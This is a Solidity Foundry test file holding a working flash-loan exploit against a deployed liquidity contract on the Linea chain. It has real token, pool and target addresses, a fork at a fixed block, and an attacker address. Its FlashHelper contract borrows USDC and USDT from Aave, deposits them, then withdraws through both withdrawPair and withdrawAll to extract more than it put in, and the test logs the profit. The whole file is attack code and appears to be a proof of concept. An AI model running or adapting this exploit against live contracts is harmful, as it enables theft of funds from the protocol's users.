// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20h { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function transferFrom(address,address,uint256) external returns(bool); }
interface IPCLh {
    function depositPair(uint256,uint256,bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256,bool,uint256,uint256) external returns (uint256,uint256);
    function balanceOf(address,uint256) external view returns (uint256);
}
interface IAavePool {
    function flashLoan(address receiverAddress, address[] calldata assets, uint256[] calldata amounts, uint256[] calldata interestRateModes, address onBehalfOf, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint128);
}
contract FlashHelper {
    address constant USDC=0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT=0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL=0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    address constant POOL=0xc47b8C00b0f69a36fa203Ffeac0334874574a8Ac;
    function onERC1155Received(address,address,uint256,uint256,bytes calldata) external pure returns(bytes4){return 0xf23a6e61;}
    function onERC1155BatchReceived(address,address,uint256[] calldata,uint256[] calldata,bytes calldata) external pure returns(bytes4){return 0xbc197c81;}
    function supportsInterface(bytes4 i) external pure returns(bool){return i==0x01ffc9a7||i==0x4e2312e0;}
    function attack(uint256 own0,uint256 own1,uint256 bor0,uint256 bor1,uint256 minProfit) external returns(uint256 out0,uint256 out1) {
        require(IERC20h(USDC).transferFrom(msg.sender,address(this),own0));
        require(IERC20h(USDT).transferFrom(msg.sender,address(this),own1));
        if(bor0>0||bor1>0){
            address[] memory assets=new address[](2); assets[0]=USDC; assets[1]=USDT;
            uint256[] memory amounts=new uint256[](2); amounts[0]=bor0; amounts[1]=bor1;
            uint256[] memory modes=new uint256[](2);
            IAavePool(POOL).flashLoan(address(this),assets,amounts,modes,address(this),"",0);
        } else {
            _run(own0,own1);
        }
        out0=IERC20h(USDC).balanceOf(address(this)); out1=IERC20h(USDT).balanceOf(address(this));
        require(out0+out1>=own0+own1+minProfit,"min profit");
        IERC20h(USDC).transfer(msg.sender,out0); IERC20h(USDT).transfer(msg.sender,out1);
    }
    function executeOperation(address[] calldata assets,uint256[] calldata amounts,uint256[] calldata premiums,address initiator,bytes calldata) external returns(bool){
        require(msg.sender==POOL && initiator==address(this),"auth");
        _run(IERC20h(USDC).balanceOf(address(this)), IERC20h(USDT).balanceOf(address(this)));
        IERC20h(assets[0]).approve(POOL,amounts[0]+premiums[0]);
        IERC20h(assets[1]).approve(POOL,amounts[1]+premiums[1]);
        return true;
    }
    function _run(uint256 a0,uint256 a1) internal {
        IERC20h(USDC).approve(PCL,type(uint256).max); IERC20h(USDT).approve(PCL,type(uint256).max);
        IPCLh(PCL).depositPair(a0,a1,true);
        uint256 sh=IPCLh(PCL).balanceOf(address(this),1);
        if(sh>1) IPCLh(PCL).withdrawPair(sh-1,true,0,0);
        IPCLh(PCL).withdrawAll();
    }
}
contract EX53Flash is Test {
    address constant ATK=address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC=0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT=0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    function setUp() public { vm.createSelectFork("https://rpc.linea.build", 32957423); }
    function test_FlashLoan() public {
        uint256 own0=12e6; uint256 own1=481e6; uint256 bor0=55e6; uint256 bor1=2455e6;
        deal(USDC,ATK,own0,false); deal(USDT,ATK,own1,false);
        vm.startPrank(ATK);
        FlashHelper h=new FlashHelper();
        IERC20h(USDC).approve(address(h),own0); IERC20h(USDT).approve(address(h),own1);
        uint256 g0=gasleft();
        (uint256 o0,uint256 o1)=h.attack(own0,own1,bor0,bor1,1);
        uint256 g1=gasleft();
        vm.stopPrank();
        emit log_named_uint("out0",o0); emit log_named_uint("out1",o1);
        emit log_named_int("profit",int256(o0+o1)-int256(own0+own1));
        emit log_named_uint("gas",g0-g1);
    }
    function test_Premium() public {
        emit log_named_uint("premium",IAavePool(0xc47b8C00b0f69a36fa203Ffeac0334874574a8Ac).FLASHLOAN_PREMIUM_TOTAL());
    }
}
